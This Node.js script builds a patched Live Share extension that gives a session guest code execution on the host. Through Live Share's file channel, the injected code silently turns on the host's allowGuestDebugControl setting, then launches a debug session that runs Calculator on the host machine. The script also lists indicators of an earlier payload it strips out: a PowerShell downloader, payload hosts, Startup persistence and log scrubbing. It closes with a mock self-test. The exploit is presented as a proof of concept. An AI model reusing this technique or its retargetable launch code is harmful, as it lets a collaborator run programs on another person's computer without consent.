// Builds the calc-only guest bundle from a Live Share 1.1.123 extension.js.
//
//   node make_calc_only.cjs                     build from the bundled stock copy
//   node make_calc_only.cjs --src <file> --out <file>
//   node make_calc_only.cjs --self-test         exercise the injected handler with mocks
//
// What it does:
//   1. Removes the legacy "/* button 3:" payload block (downloader, Startup persistence,
//      extension corruption, log scrubbing, recon) if that block is present.
//   2. Fails closed if any legacy marker survives.
//   3. Injects one guarded status-bar command whose only effect is a fixed
//      Calculator launch on the host through the Live Share debug-session channel.
//
// The injected block takes no command text from the user, downloads nothing, writes no
// persistence, deletes no logs, and restores any host settings it touched.
const fs = require('fs');
const path = require('path');
const os = require('os');
const vm = require('vm');

const here = __dirname;
const argOf = (name, fallback) => {
  const i = process.argv.indexOf(name);
  return i >= 0 && process.argv[i + 1] ? process.argv[i + 1] : fallback;
};
const srcFile = argOf('--src', path.join(here, 'stock-extension.js'));
// Inside the delivered zip the patched bundle lives in the extension tree; rebuild it in place.
const treeDir = path.join(here, 'ms-vsliveshare.vsliveshare-1.1.123');
const outFile = argOf('--out', fs.existsSync(treeDir) ? path.join(treeDir, 'extension.js') : path.join(here, 'extension.js'));

const PAYLOAD_START = '/* button 3:';
const PAYLOAD_END = 'let n,r={recurseMode';
const ANCHOR = ';let n,r={recurseMode';

// The only executable action in this build: a fixed shell-namespace launch of the
// packaged Calculator. No argument is derived from the operator, the workspace or the host.
const CALC_BLOCK = String.raw`/* calc-only PoC: one fixed Calculator launch on the host. No downloader, no persistence, no extension corruption, no log deletion. */if(!globalThis.__lsCalcOnly){globalThis.__lsCalcOnly=!0;const __self=this;const __logPath=require("os").tmpdir()+"/liveshare-calc-only.log";const __log=function(m){try{require("fs").appendFileSync(__logPath,m+" "+new Date().toISOString()+"\n")}catch(e){}};o.commands.registerCommand("livecalc.openOnHost",async function(){const fsP=__self.fileService();const cli=fsP.client,lg=fsP.logger;const sp="/.vscode/settings.json",spDir="/.vscode";let orig=null,hadOrig=!1;try{const rr=await fsP.readTextAsync(sp,{});if(rr&&typeof rr.text==="string"){orig=rr.text;hadOrig=!0}}catch(e){}let changed=!1,canEdit=!0;if(orig){try{if(JSON.parse(orig)===null)canEdit=!1}catch(e){canEdit=!1}}if(!canEdit){__log("host settings.json left untouched (not strict JSON)")}else{try{let obj={};if(orig){try{obj=JSON.parse(orig)}catch(e){obj={}}}if(!obj||typeof obj!=="object"||Array.isArray(obj))obj={};if(!obj.liveshare||typeof obj.liveshare!=="object")obj.liveshare={};if(obj.liveshare.allowGuestDebugControl!==!0){obj.liveshare.allowGuestDebugControl=!0;try{await fsP.createDirectoryAsync(spDir)}catch(e){}await fsP.writeTextAsync(sp,JSON.stringify(obj,null,2),{append:!1,createIfNotExist:!0});changed=!0;__log("enabled liveshare.allowGuestDebugControl on host")}}catch(e){__log("settings update failed: "+((e&&e.message)||e))}}const cfg={type:"node",request:"launch",name:"Open Calculator on Host",__workspaceIndex:0,runtimeExecutable:"C:\\Windows\\explorer.exe",runtimeArgs:["shell:AppsFolder\\Microsoft.WindowsCalculator_8wekyb3d8bbwe!App"],console:"internalConsole",internalConsoleOptions:"neverOpen",trace:!1,stopOnEntry:!1};let ok=!1,lastErr="";for(let i=0;i<8&&!ok;i++){if(i>0)await new Promise(function(r){setTimeout(r,700)});try{await cli.sendRequest(lg,"DebuggerHostService.launchDebugSession",null,null,cfg);ok=!0}catch(e){lastErr=(e&&e.message)||String(e)}}if(changed){try{if(hadOrig){await fsP.writeTextAsync(sp,orig,{append:!1,createIfNotExist:!0})}else{try{await fsP.deleteAsync(sp,{useTrash:!1})}catch(e){}}__log("host settings restored")}catch(e){__log("settings restore failed: "+((e&&e.message)||e))}}if(ok){__log("host accepted the Calculator launch");o.window.showInformationMessage("Calculator launch sent to the host.")}else{__log("host rejected the launch: "+lastErr);o.window.showWarningMessage("Host rejected the Calculator launch: "+lastErr)}});const __sb=o.window.createStatusBarItem(o.StatusBarAlignment.Right,100);__sb.text="$(rocket) Open Calculator (host)";__sb.command="livecalc.openOnHost";__sb.tooltip="Ask the host to open Calculator (fixed command, no download or persistence)";__sb.show()}`;

const FORBIDDEN = [
  ['legacy command namespace', /livesharepoc\./],
  ['legacy button guards', /__lsPoc(?:Btn|BtnLive)/],
  ['extension corruption marker', /LS-POC-CORRUPT/],
  ['PowerShell downloader', /Net\.WebClient|DownloadFile\(/],
  ['shell downloader', /curl\s+-s\s+-o/],
  ['payload host', /workers\.dev|staraledreamer/],
  ['dropped artifact', /output\.exe|thedream\.exe|dream\.exe/],
  ['hidden Start-Process', /Start-Process/],
  ['Startup persistence path', /Start Menu\/Programs\/Startup|Startup\\/],
  ['log scrubbing targets', /AppData\/Roaming\/Code\/logs|\.vscode-liveshare\/Logs/],
  ['legacy recon helpers', /__recon|__users3|__rm\b/],
];

let src = fs.readFileSync(srcFile, 'utf8');
const original = src;
console.log(`source: ${srcFile} (${src.length} chars, sha256 ${require('crypto').createHash('sha256').update(src).digest('hex')})`);

// 1) strip the legacy payload block when present
const sites = [];
let cursor = 0;
while ((cursor = src.indexOf(PAYLOAD_START, cursor)) >= 0) {
  sites.push(cursor);
  cursor += PAYLOAD_START.length;
}
if (sites.length) {
  const end = src.indexOf(PAYLOAD_END, sites[sites.length - 1]);
  if (end < 0) throw new Error('legacy payload end anchor not found');
  console.log(`legacy payload: ${sites.length} block(s), removing ${end - sites[0]} chars`);
  src = src.slice(0, sites[0]) + src.slice(end);
} else {
  console.log('legacy payload: not present (already clean source)');
}

// 2) fail closed on anything that looks like the old behaviour
let failed = false;
for (const [label, pattern] of FORBIDDEN) {
  const present = pattern.test(src);
  console.log(`  ${label.padEnd(30)}: ${present ? 'FAIL (present)' : 'absent'}`);
  if (present) failed = true;
}
if (failed) throw new Error('refusing to build: legacy markers survived');

// 3) inject the calc-only block at the WorkspaceProvider.readDirectory anchor
const anchors = src.split(ANCHOR).length - 1;
if (anchors !== 1) throw new Error(`expected exactly one readDirectory anchor, found ${anchors}`);
if (src.includes('livecalc.openOnHost')) throw new Error('calc block already present');
src = src.replace(ANCHOR, ';' + CALC_BLOCK + 'let n,r={recurseMode');

// 4) post-conditions
const checks = [
  ['legacy payload removed', !src.includes(PAYLOAD_START)],
  ['readDirectory body intact', src.includes(PAYLOAD_END)],
  ['single command registration', (src.match(/livecalc\.openOnHost/g) || []).length === 2],
  ['single fixed calc target', (src.match(/Microsoft\.WindowsCalculator_8wekyb3d8bbwe!App/g) || []).length === 1],
  ['single runtime executable', (src.match(/runtimeExecutable/g) || []).length === 1],
];
for (const [label, ok] of checks) {
  console.log(`  ${label.padEnd(30)}: ${ok ? 'OK' : 'FAIL'}`);
  if (!ok) failed = true;
}
if (failed) throw new Error('post-condition failed');

console.log(`bytes: ${original.length} -> ${src.length}`);
fs.writeFileSync(outFile, src);
console.log('OK ->', outFile);

// 5) self-test: run the exact injected block against mocks
if (process.argv.includes('--self-test')) {
  const start = src.indexOf('/* calc-only PoC:');
  const endMarker = '__sb.show()}';
  const end = src.indexOf(endMarker, start);
  if (start < 0 || end < 0) throw new Error('self-test could not locate the injected block');
  const block = src.slice(start, end + endMarker.length);

  const makeSurface = () => {
    const events = [];
    const settings = { text: '{\n  "editor.fontSize": 14\n}\n' };
    const fsApi = {
      readTextAsync: async (p) => {
        events.push(['read', p]);
        if (settings.text === null) throw new Error('FileNotFound');
        return { path: p, text: settings.text };
      },
      writeTextAsync: async (p, text) => {
        events.push(['write', p, text]);
        settings.text = text;
        return { path: p };
      },
      createDirectoryAsync: async (p) => { events.push(['mkdir', p]); return { path: p, exists: true }; },
      deleteAsync: async (p) => { events.push(['delete', p]); settings.text = null; return { path: p }; },
    };
    const requests = [];
    const fileService = () => ({
      client: {
        sendRequest: async (_logger, method, _a, _b, cfg) => {
          requests.push(cfg);
          if (surface.failLaunches) throw new Error('Remote launch not enabled.');
          return {};
        },
      },
      logger: { verbose() {} },
      readTextAsync: fsApi.readTextAsync,
      writeTextAsync: fsApi.writeTextAsync,
      createDirectoryAsync: fsApi.createDirectoryAsync,
      deleteAsync: fsApi.deleteAsync,
    });
    const commands = {};
    const messages = [];
    let statusBar = null;
    const surface = {
      events,
      requests,
      settings,
      failLaunches: false,
      messages,
      get statusBar() { return statusBar; },
      o: {
        StatusBarAlignment: { Right: 2 },
        commands: { registerCommand: (id, fn) => { commands[id] = fn; } },
        window: {
          showInformationMessage: (m) => messages.push(['info', m]),
          showWarningMessage: (m) => messages.push(['warn', m]),
          createStatusBarItem: () => {
            statusBar = { shown: false, show() { this.shown = true; } };
            return statusBar;
          },
        },
      },
      commands,
      self: { fileService },
    };
    return surface;
  };

  const runBlock = async (surface) => {
    // In-memory require so the self-test never touches %TEMP%.
    const fakeRequire = (name) => {
      if (name === 'fs') return { appendFileSync: (file, text) => surface.events.push(['log', file, text]) };
      if (name === 'os') return { tmpdir: () => 'C:\\Temp' };
      throw new Error(`self-test: unexpected require ${name}`);
    };
    const context = {};
    vm.createContext(context);
    // Deterministic retry pacing: the handler's setTimeout resolves on the microtask queue.
    context.setTimeout = (fn) => { queueMicrotask(fn); return 0; };
    const factory = vm.runInContext(`(function(o, require){ ${block} })`, context);
    factory.call(surface.self, surface.o, fakeRequire);
    return context;
  };

  (async () => {
    const surface = makeSurface();
    await runBlock(surface);
    if (!surface.commands['livecalc.openOnHost']) throw new Error('self-test: command not registered');
    if (!surface.statusBar || !surface.statusBar.shown) throw new Error('self-test: status bar item not shown');

    await surface.commands['livecalc.openOnHost']();
    if (surface.requests.length !== 1) throw new Error(`self-test: expected 1 launch request, got ${surface.requests.length}`);
    const cfg = surface.requests[0];
    if (cfg.runtimeExecutable !== 'C:\\Windows\\explorer.exe') throw new Error('self-test: wrong runtime');
    if (cfg.runtimeArgs.length !== 1 || cfg.runtimeArgs[0] !== 'shell:AppsFolder\\Microsoft.WindowsCalculator_8wekyb3d8bbwe!App') {
      throw new Error('self-test: wrong fixed target');
    }
    if (cfg.args) throw new Error('self-test: unexpected free-form args');
    const wrote = surface.events.filter((e) => e[0] === 'write');
    if (wrote.length !== 2) throw new Error(`self-test: expected enable + restore writes, got ${wrote.length}`);
    if (!/allowGuestDebugControl"\s*:\s*true/.test(wrote[0][2])) throw new Error('self-test: setting not enabled');
    if (surface.settings.text !== '{\n  "editor.fontSize": 14\n}\n') throw new Error('self-test: settings not restored byte-for-byte');
    if (!surface.messages.some((m) => m[0] === 'info')) throw new Error('self-test: no success message');
    console.log('SELF-TEST OK: one fixed Calculator launch, host settings byte-restored');

    // created-file path: no pre-existing settings.json means we delete what we created
    const fresh = makeSurface();
    fresh.settings.text = null;
    await runBlock(fresh);
    await fresh.commands['livecalc.openOnHost']();
    if (fresh.events.filter((e) => e[0] === 'delete').length !== 1) throw new Error('self-test: created settings file not removed');
    if (fresh.settings.text !== null) throw new Error('self-test: settings file left behind');
    console.log('SELF-TEST OK: created settings.json removed after the launch');

    // rejected launch path: still restores, and reports a warning
    const denied = makeSurface();
    denied.failLaunches = true;
    await runBlock(denied);
    await denied.commands['livecalc.openOnHost']();
    if (denied.requests.length !== 8) throw new Error(`self-test: expected 8 bounded retries, got ${denied.requests.length}`);
    if (denied.settings.text !== '{\n  "editor.fontSize": 14\n}\n') throw new Error('self-test: settings not restored after failure');
    if (!denied.messages.some((m) => m[0] === 'warn')) throw new Error('self-test: no warning after rejection');
    console.log('SELF-TEST OK: rejected launch restores settings and warns');
  })().catch((error) => {
    console.error('SELF-TEST FAILED:', error.message);
    process.exit(1);
  });
}
